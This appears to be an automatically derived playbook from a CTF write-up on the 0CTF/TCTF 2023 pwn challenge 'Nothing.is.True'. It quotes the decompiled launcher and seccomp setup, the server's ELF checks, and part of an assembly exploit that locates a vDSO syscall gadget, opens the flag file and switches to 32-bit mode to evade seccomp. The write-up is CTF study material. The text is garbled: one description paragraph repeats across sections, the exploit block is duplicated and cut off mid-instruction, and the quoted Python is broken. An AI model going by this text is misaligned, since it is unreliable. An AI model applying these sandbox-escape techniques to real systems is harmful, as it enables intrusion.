# Nothing.is.True

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7FF5FF9D2F9DDDBD`
> Repository: nobodyisnobody/write-ups
> Original path: 0CTF.TCTF.2023/pwn/Nothing.is.True/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/0CTF.TCTF.2023/pwn/Nothing.is.True/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** 0 CTF.TCTF.2023
**Difficulty:** 

## Description

The challenge authors provided a Dockerfile to build the challenge. He provided also a binary named launcherthat is used inside the docker to launch an user given elf executable file. He provided also a python script named server.pythat ask the user to calculate a pow, then it will ask to send a elf executable file that is written in local ./data/ directory with a hash filename, then it does various checks on the elf file , and if the elf file passes all the tests, the elf file will be executed via the docker by the script. let's have a look at the launcherbinary. First the main function: it checks if there is a filename argument, and pass it to the other function, execute_file_1310(char *path) This function chroot to /chroot directory, then set the seccomp before executing the file via execve(). let's examine the seccomp_setup_1250(path)function: This function copy static seccomp rules

## Concept

The challenge authors provided a Dockerfile to build the challenge. He provided also a binary named launcherthat is used inside the docker to launch an user given elf executable file. He provided also a python script named server.pythat ask the user to calculate a pow, then it will ask to send a elf executable file that is written in local ./data/ directory with a hash filename, then it does various checks on the elf file , and if the elf file passes all the tests, the elf file will be executed via the docker by the script. let's have a look at the launcherbinary. First the main function: it checks if there is a filename argument, and pass it to the other function, execute_file_1310(char *path) This function chroot to /chroot directory, then set the seccomp before executing the file via execve(). let's examine the seccomp_setup_1250(path)function: This function copy static seccomp rules

## Objective

Reproduce the documented solution for Nothing.is.True and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1 - The Challenge
- 1 - The Challenge (command 2)
- 1 - The Challenge (command 3)
- 2 - The `server.py` python script

## Tools

python, file, docker

## Phases

### analysis: 1 - The Challenge

The challenge authors provided a Dockerfile to build the challenge. He provided also a binary named launcherthat is used inside the docker to launch an user given elf executable file. He provided also a python script named server.pythat ask the user to calculate a pow, then it will ask to send a elf executable file that is written in local ./data/ directory with a hash filename, then it does various checks on the elf file , and if the elf file passes all the tests, the elf file will be executed

```c
main(int argc, char **argv, char **envp)
{
  if ( argc <= 1 )
    return 0xFFFFFFFFLL;
  execute_file_1310(argv[1]);
  return 1LL;
}
```

### analysis: 1 - The Challenge (command 2)

The challenge authors provided a Dockerfile to build the challenge. He provided also a binary named launcherthat is used inside the docker to launch an user given elf executable file. He provided also a python script named server.pythat ask the user to calculate a pow, then it will ask to send a elf executable file that is written in local ./data/ directory with a hash filename, then it does various checks on the elf file , and if the elf file passes all the tests, the elf file will be executed

```c
void execute_file_1310(char *path)
{
char *v2;

    if ( chroot("/chroot") < 0
    || chdir("/") < 0
    || setresgid(10000u, 10000u, 10000u) < 0
    || setresuid(10000u, 10000u, 10000u) < 0
    || (seccomp_setup_1250(path), v2 = 0LL, execve(path, &v2, 0LL) < 0) )// seccomp & execve
  {
    _exit(-2);
  }
}
```

### analysis: 1 - The Challenge (command 3)

The challenge authors provided a Dockerfile to build the challenge. He provided also a binary named launcherthat is used inside the docker to launch an user given elf executable file. He provided also a python script named server.pythat ask the user to calculate a pow, then it will ask to send a elf executable file that is written in local ./data/ directory with a hash filename, then it does various checks on the elf file , and if the elf file passes all the tests, the elf file will be executed

```c
uint64_t __fastcall seccomp_setup_1250(char *path)
{
  __int16 seccomp_length;
  int *rules_ptr;
  int rules[80];
  char v5;

  qmemcpy(rules, static_seccomp_2008, sizeof(rules));
  rules[39] = (int)path;                        // copy lower 32bits of path address
  v5 = static_seccomp_2008[320];
  seccomp_length = 40;                          // seccomp length
  rules[35] = HIDWORD(path);                    // copy high 32bits of path address
  rules_ptr = rules;                            // point to rules
  if ( prctl(38, 1LL, 0LL, 0LL, 0LL) || prctl(22, 2LL, &seccomp_length) )
    _exit(-1);
}
```

### analysis: 2 - The `server.py` python script

The server.py python does many checks to verify the elf file before executing it, here are the checks: So the elf executable file: must be a 64 bits elf file it should not contains any syscall or int 0x80 instructions it must not be a dynamic executable file stack must not be executable too any segment should not be writable and executable at the same time There is a limit on segment size too And it verify too elf header validity..

```python
def check_segments(elf):
    for seg in elf.iter_segments():
        if seg.header.p_filesz > 0x10000 or seg.header.p_memsz > 0x10000:
            print('Segment too large')
            return False
        elif seg.header.p_type == 'PT_INTERP' or seg.header.p_type == 'PT_DYNAMIC':
            print('No dynamic link')
            return False
        elif seg.header.p_type == 'PT_LOAD' and seg.header.p_flags & P_FLAGS.PF_W and seg.header.p_flags & P_FLAGS.PF_X:
            print('W^X')
            return False
        elif seg.header.p_type == 'PT_GNU_STACK' and seg.header.p_flags & P_FLAGS.PF_X:
            print('No executable stack')
            return False

    return True

def check_elf(data):
    if len(data) = 100):
        print('Bad ELF Header')
        return False
```

### exploitation: 4 - The exploit

and the linker script named linker.ld that we will use to have .bss segment mapped at 0x31000 and here is the command to assemble the exploit: exploit ouput: and that's all ! nobodyisnobody still pwning things..*

```bash
SECTIONS

{

. = 0x2f000;

.text : { *(.text) }

. = 0x31000;

.data : { *(.data) }

.bss : { *(.bss) }

}
```

**Expected:** [bits 64]

global start
section .text exec
start: 
; find vdso
loop1:  pop rax
        cmp rax,0x21
        jne loop1
        pop rsi
	; hardcode syscall/ret offset in vdso
	lea rbx,[rsi+0xc7b]	; store vdso syscall address in rbx

; copy hash name to address 0x31337
	mov edi,0x31337
	mov rsi,[rsp+0x118]
	cld
cpy1:	lodsb
	stosb
	test al,al
	jne cpy1

; open hash file --> fd = 3
	mov edi,0x31337
	xor rsi,rsi
	mov eax,2
	call rbx

; copy 'flag' to address 0x31337
        mov edi,0x31337
        lea rsi,[fname1]
	lodsq
	mov [rdi],rax

; open flag --> fd = 4
        xor rsi,rsi
        mov eax,2
        call rbx

	; keep low part of vdso
	sub ebx,0x1000
	and ebx,~0xfff

; switch to 32bit
        lea     rsp, [sspace]
        lea     rcx,[next2]
	mov	eax,ss
	push	rax		; ss
	push	rsp		; rsp
	push    0x0202		; eflags
        push    0x23		; cs
        push    rcx		; rip
        iretq

fname1:	db "flag",0

[bits 32]
next2:
; try to map hashfile to vdso low memory
        mov eax, 0x5a
        p
...
nasm -f elf64 exp.asm -o exp.o ; ld -e start exp.o -o exp -T linker.ld

### exploitation: 4 - The exploit (command 2)

and the linker script named linker.ld that we will use to have .bss segment mapped at 0x31000 and here is the command to assemble the exploit: exploit ouput: and that's all ! nobodyisnobody still pwning things..*

```bash
Received: 9112 bytes
File Hash: 0379bdf0a6c78bf8b3816d31be1a4e9b3219588875642e98cf116653eace0b96
Return status: 137
Output:
<REDACTED_FLAG>
Bye!
```

**Expected:** [bits 64]

global start
section .text exec
start: 
; find vdso
loop1:  pop rax
        cmp rax,0x21
        jne loop1
        pop rsi
	; hardcode syscall/ret offset in vdso
	lea rbx,[rsi+0xc7b]	; store vdso syscall address in rbx

; copy hash name to address 0x31337
	mov edi,0x31337
	mov rsi,[rsp+0x118]
	cld
cpy1:	lodsb
	stosb
	test al,al
	jne cpy1

; open hash file --> fd = 3
	mov edi,0x31337
	xor rsi,rsi
	mov eax,2
	call rbx

; copy 'flag' to address 0x31337
        mov edi,0x31337
        lea rsi,[fname1]
	lodsq
	mov [rdi],rax

; open flag --> fd = 4
        xor rsi,rsi
        mov eax,2
        call rbx

	; keep low part of vdso
	sub ebx,0x1000
	and ebx,~0xfff

; switch to 32bit
        lea     rsp, [sspace]
        lea     rcx,[next2]
	mov	eax,ss
	push	rax		; ss
	push	rsp		; rsp
	push    0x0202		; eflags
        push    0x23		; cs
        push    rcx		; rip
        iretq

fname1:	db "flag",0

[bits 32]
next2:
; try to map hashfile to vdso low memory
        mov eax, 0x5a
        p
...
nasm -f elf64 exp.asm -o exp.o ; ld -e start exp.o -o exp -T linker.ld

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `0CTF.TCTF.2023/pwn/Nothing.is.True/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/0CTF.TCTF.2023/pwn/Nothing.is.True/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
